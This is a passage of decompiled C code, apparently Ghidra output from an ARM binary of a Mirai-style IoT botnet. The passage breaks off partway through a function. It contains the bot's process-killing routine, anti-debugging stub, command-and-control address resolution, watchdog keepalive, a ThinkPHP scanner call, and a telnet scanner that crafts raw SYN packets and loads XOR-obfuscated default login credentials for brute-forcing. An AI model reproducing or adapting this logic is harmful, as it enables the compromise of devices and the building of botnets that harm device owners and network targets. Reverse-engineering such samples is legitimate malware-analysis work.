              if (((_Var2 == iVar5) || (_Var2 = getppid(), _Var2 == iVar5)) ||
                 (iVar12 = util_strcmp(acStack_2028,*piVar14), iVar12 != 0)) goto LAB_00015ba8;
              iVar12 = open(acStack_2028,0);
              if (iVar12 == -1) {
                kill(iVar5,9);
              }
              close(iVar12);
            }
            iVar12 = open(acStack_20a8,0);
            if (iVar12 != -1) {
              table_unlock_val(0x12);
              table_unlock_val(0x13);
              iVar6 = table_retrieve_val(0x12,&local_2110);
              iVar9 = table_retrieve_val(0x13,&local_210c);
              while (sVar7 = read(iVar12,acStack_1028,0x1000), 0 < sVar7) {
                if (local_2110 <= sVar7) {
                  iVar10 = 0;
                  pcVar13 = acStack_1028;
                  do {
                    pcVar11 = pcVar13 + 1;
                    if (*pcVar13 == *(char *)(iVar6 + iVar10)) {
                      iVar10 = iVar10 + 1;
                      if (local_2110 == iVar10) goto LAB_00015e0c;
                    }
                    else {
                      iVar10 = 0;
                    }
                    pcVar13 = pcVar11;
                  } while (acStack_1028 + sVar7 != pcVar11);
                }
                if (local_210c <= sVar7) {
                  iVar10 = 0;
                  pcVar13 = acStack_1028;
                  do {
                    pcVar11 = pcVar13 + 1;
                    if (*pcVar13 == *(char *)(iVar9 + iVar10)) {
                      iVar10 = iVar10 + 1;
                      if (local_210c == iVar10) goto LAB_00015e0c;
                    }
                    else {
                      iVar10 = 0;
                    }
                    pcVar13 = pcVar11;
                  } while (acStack_1028 + sVar7 != pcVar11);
                }
              }
              table_lock_val(0x12);
              table_lock_val(0x13);
              close(iVar12);
            }
            goto LAB_00015e30;
          }
          goto LAB_00015ba8;
        }
LAB_00015e64:
        closedir(__dirp);
      }
    }
  }
  return;
LAB_00015e0c:
  table_lock_val(0x12);
  table_lock_val(0x13);
  close(iVar12);
  kill(iVar5,9);
LAB_00015e30:
  util_zero(acStack_20a8,0x40);
  util_zero(auStack_2068,0x40);
  iVar12 = iVar5;
LAB_00015e4c:
  sleep(1);
  pdVar8 = readdir64(__dirp);
  if (pdVar8 == (dirent64 *)0x0) goto LAB_00015e64;
  goto LAB_00015bb8;
}

// ---- anti_gdb_entry @ 00015fc8 ----

void anti_gdb_entry(void)

{
  *(int *)(DAT_00015fe0 + 0x15fd8) = DAT_00015fe4 + 0x15fdc;
  return;
}

// ---- teardown_connection @ 00015fe8 ----

void teardown_connection(void)

{
  if (*(int *)(DAT_0001601c + 0x15ff8) != -1) {
    close(*(int *)(DAT_0001601c + 0x15ff8));
  }
  *(undefined4 *)(DAT_00016020 + 0x16010) = 0xffffffff;
  sleep(1);
  return;
}

// ---- recv_full @ 00016024 ----

uint recv_full(uint param_1,int param_2,uint param_3)

{
  ssize_t sVar1;
  int *piVar2;
  int iVar3;
  uint uVar4;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined4 local_b0;
  undefined4 local_ac;
  int aiStack_a8 [33];
  
  uVar4 = 0;
  do {
    sVar1 = recv(param_1,(void *)(param_2 + uVar4),param_3 - uVar4,0x4000);
    if (sVar1 < 1) {
      if (sVar1 == 0) {
        return uVar4;
      }
      piVar2 = __errno_location();
      if (*piVar2 != 4) {
        if (*piVar2 != 0xb) {
          return uVar4;
        }
        memset(aiStack_a8,0,0x80);
        local_b8 = 2;
        local_b4 = 0;
        aiStack_a8[param_1 >> 5] = 1 << (param_1 & 0x1f);
        local_b0 = 0;
        local_ac = 0;
        iVar3 = __select_time64(param_1 + 1,aiStack_a8,0,0,&local_b8);
        if (iVar3 < 1) {
          return uVar4;
        }
      }
    }
    else {
      uVar4 = uVar4 + sVar1;
    }
    if (param_3 <= uVar4) {
      return uVar4;
    }
  } while( true );
}

// ---- resolve_cnc_addr @ 00016108 ----

void resolve_cnc_addr(void)

{
  undefined1 *puVar1;
  undefined4 uVar2;
  undefined2 *puVar3;
  in_addr_t iVar4;
  int extraout_r1;
  int iVar5;
  int iVar6;
  
  puVar1 = (undefined1 *)resolv_lookup(DAT_000161a0 + 0x16118);
  iVar5 = DAT_000161a4 + 0x16128;
  if (puVar1 != (undefined1 *)0x0) {
    iVar6 = *(int *)(puVar1 + 4);
    uVar2 = rand_next();
    __aeabi_uidivmod(uVar2,*puVar1);
    iVar5 = *(int *)(iVar5 + DAT_000161a8);
    *(undefined4 *)(iVar5 + 4) = *(undefined4 *)(iVar6 + extraout_r1 * 4);
    resolv_entries_free(puVar1);
    table_unlock_val(1);
    puVar3 = (undefined2 *)table_retrieve_val(1,0);
    *(undefined2 *)(iVar5 + 2) = *puVar3;
    table_lock_val(1);
    return;
  }
  iVar4 = inet_addr((char *)(DAT_000161ac + 0x1618c));
  *(in_addr_t *)(*(int *)(iVar5 + DAT_000161a8) + 4) = iVar4;
  return;
}

// ---- watchdog_maintain @ 000161b0 ----

void watchdog_maintain(void)

{
  ulong __request;
  __pid_t _Var1;
  char *pcVar2;
  int __fd;
  undefined4 local_14 [2];
  
  _Var1 = fork();
  *(__pid_t *)(DAT_00016290 + 0x161e0) = _Var1;
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  local_14[0] = 1;
  table_unlock_val(0x18);
  table_unlock_val(0x19);
  pcVar2 = (char *)table_retrieve_val(0x18,0);
  __fd = open(pcVar2,2);
  if (__fd == -1) {
    pcVar2 = (char *)table_retrieve_val(0x19,0);
    __fd = open(pcVar2,2);
    if (__fd == -1) {
      table_lock_val(0x18);
      table_lock_val(0x19);
      exit(0);
    }
  }
  ioctl(__fd,DAT_00016294,local_14);
  __request = DAT_00016298;
  do {
    ioctl(__fd,__request,0);
    sleep(10);
  } while( true );
}

// ---- start_scanner @ 0001629c ----

void start_scanner(void)

{
  uint __seed;
  
  sysconf(0x54);
  __seed = __time64(0);
  srand(__seed);
  rand();
  thinkphp_scanner();
  scanner_init();
  return;
}

// ---- rand_init @ 000162c8 ----

void rand_init(void)

{
  undefined4 uVar1;
  uint uVar2;
  uint uVar3;
  uint *puVar4;
  
  uVar1 = __time64(0);
  *(undefined4 *)(DAT_00016328 + 0x162e0) = uVar1;
  uVar2 = getpid();
  uVar3 = getppid();
  puVar4 = (uint *)(DAT_0001632c + 0x162fc);
  *puVar4 = uVar2 ^ uVar3;
  uVar2 = clock();
  uVar3 = *puVar4;
  puVar4 = (uint *)(DAT_00016334 + 0x16318);
  *(uint *)(DAT_00016330 + 0x16314) = uVar2;
  *puVar4 = uVar3 ^ uVar2;
  return;
}

// ---- rand_next @ 00016338 ----

void rand_next(void)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  
  puVar2 = (uint *)(DAT_0001638c + 0x16348);
  uVar4 = *(uint *)(DAT_00016390 + 0x16350);
  *(uint *)(DAT_00016390 + 0x16350) = *puVar2;
  puVar5 = (uint *)(DAT_00016394 + 0x16364);
  puVar1 = (uint *)(DAT_00016398 + 0x1636c);
  *puVar2 = *puVar5;
  uVar3 = *puVar1;
  uVar4 = uVar4 ^ uVar4 << 0xb;
  *puVar5 = uVar3;
  *puVar1 = uVar3 ^ uVar3 >> 0x13 ^ uVar4 ^ uVar4 >> 8;
  return;
}

// ---- rand_str @ 0001639c ----

void rand_str(uint *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  
  if (param_2 < 1) {
    return;
  }
  uVar7 = *(uint *)(DAT_000164f0 + 0x163b8);
  uVar8 = *(uint *)(DAT_000164f8 + 0x163cc);
  uVar6 = *(uint *)(DAT_000164f4 + 0x163c8);
  uVar9 = *(uint *)(DAT_000164fc + 0x163d8);
  bVar1 = false;
  uVar10 = uVar9;
  uVar2 = uVar7;
  uVar11 = uVar6;
  uVar12 = uVar8;
  while( true ) {
    uVar5 = uVar2;
    uVar2 = uVar10;
    uVar10 = uVar11 ^ uVar11 << 0xb;
    uVar10 = uVar2 ^ uVar2 >> 0x13 ^ uVar10 ^ uVar10 >> 8;
    if (param_2 < 4) {
      uVar10 = uVar11 ^ uVar11 << 0xb;
      uVar10 = uVar2 ^ uVar2 >> 0x13 ^ uVar10 ^ uVar10 >> 8;
      if (param_2 == 1) {
        if (bVar1) {
          uVar7 = uVar5;
          uVar6 = uVar11;
          uVar9 = uVar2;
          uVar8 = uVar12;
        }
        uVar6 = uVar6 ^ uVar6 << 0xb;
        *(uint *)(DAT_00016510 + 0x164b0) = uVar9;
        uVar6 = uVar9 ^ uVar9 >> 0x13 ^ uVar6 ^ uVar6 >> 8;
        puVar3 = (uint *)(DAT_00016518 + 0x164d8);
        puVar4 = (uint *)(DAT_0001651c + 0x164dc);
        *(uint *)(DAT_00016514 + 0x164d4) = uVar8;
        *puVar3 = uVar7;
        *puVar4 = uVar6;
        *(char *)param_1 = (char)uVar6;
        return;
      }
      param_2 = param_2 + -2;
      *(short *)param_1 = (short)uVar10;
      param_1 = (uint *)((int)param_1 + 2);
    }
    else {
      *param_1 = uVar10;
      param_2 = param_2 + -4;
      param_1 = param_1 + 1;
    }
    if (param_2 == 0) break;
    bVar1 = true;
    uVar11 = uVar12;
    uVar12 = uVar5;
  }
  *(uint *)(DAT_00016500 + 0x16464) = uVar10;
  *(uint *)(DAT_00016504 + 0x16470) = uVar2;
  puVar3 = (uint *)(DAT_0001650c + 0x16484);
  *(uint *)(DAT_00016508 + 0x16480) = uVar5;
  *puVar3 = uVar12;
  return;
}

// ---- rand_alpha_str @ 00016520 ----

void rand_alpha_str(char *param_1,int param_2)

{
  char *pcVar1;
  undefined4 uVar2;
  uint *puVar3;
  int extraout_r1;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  uint *puVar7;
  uint *puVar8;
  uint *puVar9;
  uint uVar10;
  char acStack_48 [36];
  
  table_unlock_val(0x1d);
  pcVar1 = (char *)table_retrieve_val(0x1d,0);
  strcpy(acStack_48,pcVar1);
  if (param_2 != 0) {
    puVar9 = (uint *)(DAT_000165f4 + 0x16574);
    puVar8 = (uint *)(DAT_000165f8 + 0x16578);
    puVar7 = (uint *)(DAT_000165fc + 0x1657c);
    pcVar1 = param_1;
    do {
      puVar3 = (uint *)(DAT_00016600 + 0x16584);
      uVar4 = *puVar3;
      uVar5 = *puVar9;
      uVar5 = uVar5 ^ uVar5 << 0xb;
      uVar10 = *puVar7;
      uVar5 = uVar4 ^ uVar4 >> 0x13 ^ uVar5 ^ uVar5 >> 8;
      *puVar9 = *puVar8;
      *puVar8 = uVar10;
      *puVar7 = uVar4;
      *puVar3 = uVar5;
      uVar2 = util_strlen(acStack_48);
      __aeabi_uidivmod(uVar5,uVar2);
      pcVar6 = pcVar1 + 1;
      *pcVar1 = acStack_48[extraout_r1];
      pcVar1 = pcVar6;
    } while (param_1 + (param_2 - (int)pcVar6) != (char *)0x0);
  }
  table_lock_val(0x1d);
  return;
}

// ---- resolv_lookup @ 00016604 ----

byte * resolv_lookup(char *param_1)

{
  char cVar1;
  byte bVar2;
  byte bVar3;
  undefined4 uVar4;
  uint16_t uVar5;
  uint16_t uVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  uint __fd;
  ssize_t sVar10;
  uint uVar11;
  uint uVar12;
  byte *pbVar13;
  char cVar14;
  byte *pbVar15;
  char *pcVar16;
  undefined2 *puVar17;
  uint uVar18;
  uint uVar19;
  char *pcVar20;
  char *pcVar22;
  int iVar23;
  uint uVar24;
  uint uVar25;
  byte abStackY_c828 [46912];
  byte *local_10d8;
  char *local_10d0;
  sockaddr local_10b8;
  uint auStack_10a8 [32];
  undefined2 local_1028;
  uint16_t local_1026;
  uint16_t local_1024;
  char local_101c;
  undefined2 local_101b;
  uint16_t auStack_1019 [1016];
  ushort local_828 [3];
  uint16_t local_822;
  char acStack_81c [5];
  byte abStack_817 [2035];
  char *pcVar21;
  
  local_10d8 = (byte *)calloc(1,8);
  iVar7 = util_strlen(param_1);
  if (iVar7 < 0) {
    puVar17 = &local_101b;
  }
  else {
    cVar14 = '\0';
    pcVar16 = (char *)&local_101b;
    pcVar22 = &local_101c;
    pcVar21 = param_1;
    do {
      pcVar20 = pcVar21 + 1;
      cVar1 = *pcVar21;
      if (cVar1 == '\0' || cVar1 == '.') {
        *pcVar22 = cVar14;
        pcVar22 = pcVar16;
        cVar14 = '\0';
      }
      else {
        *pcVar16 = cVar1;
        cVar14 = cVar14 + '\x01';
      }
      pcVar16 = pcVar16 + 1;
      pcVar21 = pcVar20;
    } while (param_1 + iVar7 + 1 != pcVar20);
    puVar17 = (undefined2 *)((int)auStack_1019 + iVar7 + -1);
  }
  local_10d0 = &local_101c;
  *(undefined1 *)puVar17 = 0;
  iVar7 = util_strlen(local_10d0);
  local_10b8.sa_family = 0;
  local_10b8.sa_data[0] = '\0';
  local_10b8.sa_data[1] = '\0';
  local_10b8.sa_data[2] = '\0';
  local_10b8.sa_data[3] = '\0';
  local_10b8.sa_data[4] = '\0';
  local_10b8.sa_data[5] = '\0';
  local_10b8.sa_data[6] = '\0';
  local_10b8.sa_data[7] = '\0';
  local_10b8.sa_data[8] = '\0';
  local_10b8.sa_data[9] = '\0';
  local_10b8.sa_data[10] = '\0';
  local_10b8.sa_data[0xb] = '\0';
  local_10b8.sa_data[0xc] = '\0';
  local_10b8.sa_data[0xd] = '\0';
  iVar8 = util_strlen(local_10d0);
  uVar9 = rand_next();
  uVar9 = uVar9 + (uint)((ulonglong)DAT_00016b48 * (ulonglong)uVar9 >> 0x2f);
  util_zero(&local_10b8);
  local_10b8.sa_family = 2;
  local_10b8.sa_data._2_4_ = htonl(DAT_00016b4c);
  uVar5 = htons(0x35);
  local_10b8.sa_data._0_2_ = uVar5;
  local_1028 = (undefined2)(uVar9 * 0x10000 >> 0x10);
  local_1026 = htons(0x100);
  local_1024 = htons(1);
  uVar5 = htons(1);
  *(uint16_t *)(local_10d0 + iVar7 + 1) = uVar5;
  uVar5 = htons(1);
  iVar23 = 3;
  *(uint16_t *)((int)auStack_1019 + iVar7) = uVar5;
  do {
    while (__fd = socket(2,2,0), __fd == 0xffffffff) {
      sleep(1);
      iVar23 = iVar23 + -1;
      if (iVar23 == 0) {
LAB_000168bc:
        close(__fd);
        if (*local_10d8 == 0) {
          if (*(int *)(local_10d8 + 4) != 0) {
            free();
          }
          free(local_10d8);
          local_10d8 = (byte *)0x0;
        }
        return local_10d8;
      }
    }
    iVar7 = connect(__fd,&local_10b8,0x10);
    if ((iVar7 == -1) || (sVar10 = send(__fd,&local_1028,iVar8 + 0x11,0x4000), sVar10 == -1)) {
      sleep(1);
    }
    else {
      uVar11 = fcntl(3,__fd,0);
      fcntl(4,__fd,uVar11 | 0x800);
      memset(auStack_10a8,0,0x80);
      auStack_10a8[__fd >> 5] = 1 << (__fd & 0x1f);
      iVar7 = __select_time64(__fd + 1,auStack_10a8,0);
      if (iVar7 == -1) goto LAB_000168bc;
      if (iVar7 != 0) {
        uVar11 = auStack_10a8[__fd >> 5] >> (__fd & 0x1f) & 1;
        if (uVar11 == 0) goto LAB_000168bc;
        uVar12 = recvfrom(__fd,local_828,0x800,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
        iVar7 = util_strlen(local_10d0);
        if (iVar7 + 0x11U <= uVar12) {
          local_10d0 = acStack_81c;
          iVar7 = util_strlen(local_10d0);
          if (((uint)local_828[0] == (uVar9 & 0xffff)) && (local_822 != 0)) {
            uVar5 = ntohs(local_822);
            uVar12 = DAT_00016b50;
            uVar9 = uVar5 - 1 & 0xffff;
            if (uVar5 != 0) {
              pbVar13 = abStack_817 + iVar7;
              do {
                uVar18 = (uint)*pbVar13;
                uVar24 = uVar11;
                if (uVar18 != 0) {
                  uVar24 = 1;
                  pbVar15 = pbVar13;
                  uVar19 = 0;
                  do {
                    while (uVar18 < 0xc0) {
                      uVar18 = (uint)pbVar15[1];
                      if (uVar19 == 0) {
                        uVar24 = uVar24 + 1;
                      }
                      pbVar15 = pbVar15 + 1;
                      if (uVar18 == 0) goto LAB_000169c0;
                    }
                    pbVar15 = (byte *)((int)local_828 + (uint)pbVar15[1] + uVar18 * 0x100 + -0xc000)
                    ;
                    uVar18 = (uint)*pbVar15;
                    uVar19 = uVar11;
                  } while (uVar18 != 0);
LAB_000169c0:
                  if (uVar19 == 1) {
                    uVar24 = uVar24 + 1;
                  }
                }
                bVar2 = pbVar13[uVar24];
                bVar3 = pbVar13[uVar24 + 1];
                uVar5 = htons(1);
                if ((CONCAT11(bVar3,bVar2) == uVar5) &&
                   (uVar5 = *(uint16_t *)(pbVar13 + uVar24 + 2), uVar6 = htons(1), uVar5 == uVar6))
                {
                  uVar5 = ntohs(*(uint16_t *)(pbVar13 + uVar24 + 8));
                  if (uVar5 == 4) {
                    bVar2 = *local_10d8;
                    uVar4 = *(undefined4 *)(pbVar13 + uVar24 + 10);
                    iVar8 = bVar2 + 1;
                    iVar7 = realloc(*(undefined4 *)(local_10d8 + 4),iVar8 * 4);
                    *local_10d8 = (byte)iVar8;
                    *(undefined4 *)(iVar7 + (uint)bVar2 * 4) = uVar4;
                    *(int *)(local_10d8 + 4) = iVar7;
                  }
                  uVar5 = ntohs(*(uint16_t *)(pbVar13 + uVar24 + 8));
                  uVar18 = (uint)uVar5;
                }
                else {
                  uVar19 = (uint)pbVar13[uVar24 + 10];
                  uVar18 = uVar11;
                  if (uVar19 != 0) {
                    uVar18 = 1;
                    pbVar15 = pbVar13 + uVar24 + 10;
                    uVar25 = 0;
                    do {
                      while (uVar19 < 0xc0) {
                        uVar19 = (uint)pbVar15[1];
                        if (uVar25 == 0) {
                          uVar18 = uVar18 + 1;
                        }
                        pbVar15 = pbVar15 + 1;
                        if (uVar19 == 0) goto LAB_00016a4c;
                      }
                      pbVar15 = (byte *)((int)local_828 +
                                        (uint)pbVar15[1] + uVar19 * 0x100 + -0xc000);
                      uVar19 = (uint)*pbVar15;
                      uVar25 = uVar11;
                    } while (uVar19 != 0);
LAB_00016a4c:
                    if (uVar25 == 1) {
                      uVar18 = uVar18 + 1;
                    }
                  }
                }
                pbVar13 = pbVar13 + uVar24 + 10 + uVar18;
                uVar9 = uVar9 - 1 & 0xffff;
              } while (uVar9 != uVar12);
            }
            goto LAB_000168bc;
          }
        }
      }
    }
    if (iVar23 == 1) goto LAB_000168bc;
    iVar23 = iVar23 + -1;
    close(__fd);
  } while( true );
}

// ---- resolv_entries_free @ 00016b54 ----

void resolv_entries_free(int param_1)

{
  if (param_1 != 0) {
    if (*(int *)(param_1 + 4) != 0) {
      free();
    }
    free(param_1);
  }
  return;
}

// ---- setup_connection.constprop.0 @ 00016b7c ----

void setup_connection_constprop_0(int param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_28;
  
  local_28.sa_family = 0;
  local_28.sa_data[0] = '\0';
  local_28.sa_data[1] = '\0';
  local_28.sa_data[2] = '\0';
  local_28.sa_data[3] = '\0';
  local_28.sa_data[4] = '\0';
  local_28.sa_data[5] = '\0';
  local_28.sa_data[6] = '\0';
  local_28.sa_data[7] = '\0';
  local_28.sa_data[8] = '\0';
  local_28.sa_data[9] = '\0';
  local_28.sa_data[10] = '\0';
  local_28.sa_data[0xb] = '\0';
  local_28.sa_data[0xc] = '\0';
  local_28.sa_data[0xd] = '\0';
  iVar1 = socket(2,1,0);
  *(int *)(param_1 + 4) = iVar1;
  if (iVar1 != -1) {
    *(undefined4 *)(param_1 + 0x18) = 0;
    util_zero(param_1 + 0x1c,0x100);
    iVar1 = *(int *)(param_1 + 4);
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_28.sa_data._2_4_ = *(undefined4 *)(param_1 + 0x10);
    *(undefined4 *)(param_1 + 8) = *(undefined4 *)(DAT_00016c40 + 0x16c08);
    *(undefined4 *)(param_1 + 0xc) = 1;
    local_28.sa_data._0_2_ = *(undefined2 *)(param_1 + 0x14);
    local_28.sa_family = 2;
    connect(*(int *)(param_1 + 4),&local_28,0x10);
  }
  return;
}

// ---- add_auth_entry @ 00016c44 ----

void add_auth_entry(undefined4 param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  uint *puVar4;
  int iVar5;
  ushort *puVar6;
  uint *puVar7;
  uint uVar8;
  uint *puVar9;
  int *piVar10;
  int *piVar11;
  int iVar12;
  
  piVar11 = (int *)(DAT_00016e58 + 0x16c54);
  piVar10 = (int *)(DAT_00016e5c + 0x16c64);
  iVar2 = realloc(*piVar10,(*piVar11 + 1) * 0x10,param_3,param_4,param_4);
  *piVar10 = iVar2;
  iVar12 = *piVar11;
  uVar3 = util_strlen(param_1);
  puVar4 = (uint *)malloc(uVar3 + 1);
  util_memcpy(puVar4,param_1,uVar3 + 1);
  uVar8 = DAT_00016e60;
  if (0 < (int)uVar3) {
    if (uVar3 - 1 < 3) {
      uVar8 = 0;
    }
    else {
      puVar9 = puVar4;
      do {
        puVar7 = puVar9 + 1;
        *puVar9 = *puVar9 ^ uVar8;
        puVar9 = puVar7;
      } while (puVar7 != (uint *)((int)puVar4 + (uVar3 & 0xfffffffc)));
      uVar8 = uVar3 & 0xfffffffc;
      if (uVar3 == uVar8) goto LAB_00016d28;
    }
    *(byte *)((int)puVar4 + uVar8) = *(byte *)((int)puVar4 + uVar8) ^ 0x54;
    iVar5 = uVar8 + 1;
    if (iVar5 < (int)uVar3) {
      *(byte *)((int)puVar4 + iVar5) = *(byte *)((int)puVar4 + iVar5) ^ 0x54;
      iVar5 = uVar8 + 2;
      if (iVar5 < (int)uVar3) {
        *(byte *)((int)puVar4 + iVar5) = *(byte *)((int)puVar4 + iVar5) ^ 0x54;
      }
    }
  }
LAB_00016d28:
  piVar10 = (int *)(DAT_00016e64 + 0x16d38);
  piVar11 = (int *)(DAT_00016e68 + 0x16d3c);
  *(uint **)(iVar2 + iVar12 * 0x10) = puVar4;
  iVar2 = *piVar10 + *piVar11 * 0x10;
  *(char *)(iVar2 + 0xc) = (char)uVar3;
  uVar3 = util_strlen(param_2);
  puVar4 = (uint *)malloc(uVar3 + 1);
  util_memcpy(puVar4,param_2,uVar3 + 1);
  uVar8 = DAT_00016e60;
  if (0 < (int)uVar3) {
    if (uVar3 - 1 < 3) {
      uVar8 = 0;
    }
    else {
      puVar9 = puVar4;
      do {
        puVar7 = puVar9 + 1;
        *puVar9 = *puVar9 ^ uVar8;
        puVar9 = puVar7;
      } while (puVar7 != (uint *)((int)puVar4 + (uVar3 & 0xfffffffc)));
      uVar8 = uVar3 & 0xfffffffc;
      if (uVar8 == uVar3) goto LAB_00016df0;
    }
    *(byte *)((int)puVar4 + uVar8) = *(byte *)((int)puVar4 + uVar8) ^ 0x54;
    iVar12 = uVar8 + 1;
    if (iVar12 < (int)uVar3) {
      *(byte *)((int)puVar4 + iVar12) = *(byte *)((int)puVar4 + iVar12) ^ 0x54;
      iVar12 = uVar8 + 2;
      if (iVar12 < (int)uVar3) {
        *(byte *)((int)puVar4 + iVar12) = *(byte *)((int)puVar4 + iVar12) ^ 0x54;
      }
    }
  }
LAB_00016df0:
  iVar12 = *(int *)(DAT_00016e6c + 0x16e00);
  puVar6 = (ushort *)(DAT_00016e74 + 0x16e14);
  iVar5 = *(int *)(DAT_00016e70 + 0x16e04) + iVar12 * 0x10;
  *(int *)(DAT_00016e6c + 0x16e00) = iVar12 + 1;
  uVar1 = *puVar6;
  *(uint **)(iVar2 + 4) = puVar4;
  *(char *)(iVar5 + 0xd) = (char)uVar3;
  *(ushort *)(iVar5 + 8) = uVar1;
  uVar1 = (ushort)(((uint)uVar1 + param_3) * 0x10000 >> 0x10);
  *(ushort *)(iVar5 + 10) = uVar1;
  *puVar6 = uVar1;
  return;
}

// ---- scanner_init @ 00016e78 ----

void scanner_init(void)

{
  bool bVar1;
  uint uVar2;
  size_t __n;
  uint16_t __netshort;
  uint16_t uVar3;
  undefined2 uVar4;
  uint16_t uVar5;
  __pid_t _Var6;
  int iVar7;
  undefined4 uVar8;
  void *pvVar9;
  uint uVar10;
  int *piVar11;
  ssize_t sVar12;
  uint32_t uVar13;
  uint uVar14;
  uint uVar15;
  char *pcVar16;
  void *pvVar17;
  int *piVar18;
  undefined1 *puVar19;
  undefined4 uVar20;
  byte bVar21;
  uint extraout_r1;
  int *piVar22;
  byte *pbVar23;
  undefined4 *puVar24;
  int extraout_r1_00;
  char cVar25;
  char cVar26;
  byte bVar27;
  int *piVar28;
  int *piVar29;
  void *pvVar30;
  undefined4 *puVar31;
  int *piVar32;
  char *pcVar33;
  int iVar34;
  int *piVar35;
  int iVar36;
  int iVar37;
  int *piVar38;
  int *__buf;
  bool bVar39;
  bool bVar40;
  bool bVar41;
  uint uVar42;
  uint uVar43;
  uint uVar44;
  uint uVar45;
  int iVar46;
  uint uVar47;
  size_t *psVar48;
  uint uVar49;
  bool bVar50;
  bool bVar51;
  bool bVar52;
  bool bVar53;
  bool bVar54;
  bool bVar55;
  bool bVar56;
  bool bVar57;
  bool bVar58;
  bool bVar59;
  bool bVar60;
  bool bVar61;
  bool bVar62;
  bool bVar63;
  bool bVar64;
  bool bVar65;
  bool bVar66;
  int local_780;
  uint local_76c;
  uint local_764;
  uint local_75c;
  uint local_758;
  uint local_74c;
  uint local_72c;
  undefined1 local_6c3;
  undefined2 local_6c2;
  int local_6c0;
  int local_6bc;
  undefined4 local_6b8;
  undefined4 local_6b4;
  undefined4 local_6b0;
  undefined4 local_6ac;
  sockaddr local_6a4;
  sockaddr local_694 [8];
  sockaddr local_614;
  int local_604;
  uint16_t local_600;
  uint16_t local_5fe;
  uint32_t local_5f8;
  byte local_5f3;
  
  _Var6 = fork();
  iVar34 = DAT_000177b8 + 0x16eac;
  **(__pid_t **)(iVar34 + DAT_000177bc) = _Var6;
  if (0 < _Var6 || _Var6 == -1) {
    return;
  }
  iVar7 = util_local_addr();
  piVar28 = *(int **)(iVar34 + DAT_000177c0);
  *piVar28 = iVar7;
  rand_init();
  uVar8 = __time64(0);
  *(undefined4 *)(DAT_000177c4 + 0x16ef4) = uVar8;
  pvVar9 = calloc(0x100,0x120);
  piVar29 = *(int **)(iVar34 + DAT_000177c8);
  *piVar29 = (int)pvVar9;
  pvVar30 = (void *)((int)pvVar9 + 0x12000);
  do {
    *(undefined4 *)((int)pvVar9 + 0xc) = 0;
    *(undefined4 *)((int)pvVar9 + 4) = 0xffffffff;
    pvVar9 = (void *)((int)pvVar9 + 0x120);
  } while (pvVar30 != pvVar9);
  local_6c0 = 0x100;
  iVar7 = socket(2,3,6);
  piVar35 = *(int **)(iVar34 + DAT_000177cc);
  *piVar35 = iVar7;
  uVar10 = fcntl(iVar7,3,0);
  fcntl(iVar7,4,uVar10 | 0x800);
  local_6c0 = 1;
  iVar34 = setsockopt(*piVar35,0,3,&local_6c0,4);
  uVar10 = DAT_000177d0;
  if (iVar34 != 0) {
    close(*piVar35);
    uVar10 = DAT_000177d0;
  }
  do {
    __netshort = rand_next();
    uVar3 = ntohs(__netshort);
    iVar34 = DAT_000177d4;
  } while (uVar3 <= uVar10);
  *(undefined1 *)(DAT_000177d4 + 0x16fdc) = 0x45;
  uVar3 = htons(0x28);
  *(uint16_t *)(iVar34 + 0x16fde) = uVar3;
  uVar4 = rand_next();
  *(undefined2 *)(iVar34 + 0x16fe0) = uVar4;
  *(undefined2 *)(iVar34 + 0x16fe4) = 0x640;
  uVar3 = htons(0x17);
  *(uint16_t *)(iVar34 + 0x16ff0) = __netshort;
  *(byte *)(iVar34 + 0x16ffc) = *(byte *)(iVar34 + 0x16ffc) & 0x5f | 0x50;
  *(uint16_t *)(iVar34 + 0x16ff2) = uVar3;
  uVar4 = rand_next();
  iVar37 = DAT_000177d8 + 0x17038;
  iVar36 = DAT_000177dc + 0x1703c;
  *(byte *)(iVar34 + 0x16ffd) = *(byte *)(iVar34 + 0x16ffd) | 2;
  *(undefined2 *)(iVar34 + 0x16ffe) = uVar4;
  add_auth_entry(iVar37,iVar36,7);
  add_auth_entry(iVar37,iVar37,0xe);
  add_auth_entry(iVar37,DAT_000177e0 + 0x17074,0xd);
  add_auth_entry(iVar37,DAT_000177e4 + 0x17088,0xf);
  add_auth_entry(iVar37,DAT_000177e8 + 0x1709c,0xf);
  iVar34 = DAT_000177f0;
  add_auth_entry(iVar37,DAT_000177ec + 0x170b0,0xf);
  iVar34 = iVar34 + 0x170c0;
  add_auth_entry(iVar34,DAT_000177f4 + 0x170cc,10);
  add_auth_entry(iVar34,DAT_000177f8 + 0x170e0,9);
  iVar7 = DAT_000177fc + 0x170f0;
  add_auth_entry(iVar34,DAT_00017800 + 0x170fc,10);
  add_auth_entry(iVar34,iVar7,9);
  add_auth_entry(iVar34,DAT_00017804 + 0x17120,0xc);
  add_auth_entry(iVar34,DAT_00017808 + 0x17134,9);
  add_auth_entry(iVar34,iVar37,0xb);
  add_auth_entry(iVar34,DAT_0001780c + 0x17158,0x10);
  add_auth_entry(iVar34,DAT_00017810 + 0x1716c,0xf);
  add_auth_entry(iVar34,DAT_00017814 + 0x17180,10);
  add_auth_entry(iVar34,DAT_00017818 + 0x17194,0xb);
  add_auth_entry(iVar34,DAT_0001781c + 0x171a8,0xd);
  iVar46 = DAT_00017820 + 0x171b8;
  add_auth_entry(iVar34,DAT_00017824 + 0x171c4,0xc);
  add_auth_entry(iVar46,iVar36,5);
  add_auth_entry(iVar46,iVar46,10);
  iVar34 = DAT_00017830;
  iVar37 = DAT_00017828 + 0x17200;
  add_auth_entry(iVar46,DAT_0001782c + 0x17204,10);
  iVar34 = iVar34 + 0x1720c;
  add_auth_entry(iVar46,iVar37,0xb);
  add_auth_entry(iVar34,iVar36,4);
  add_auth_entry(iVar34,iVar34,8);
  add_auth_entry(iVar34,iVar37,10);
  add_auth_entry(iVar7,iVar36,5);
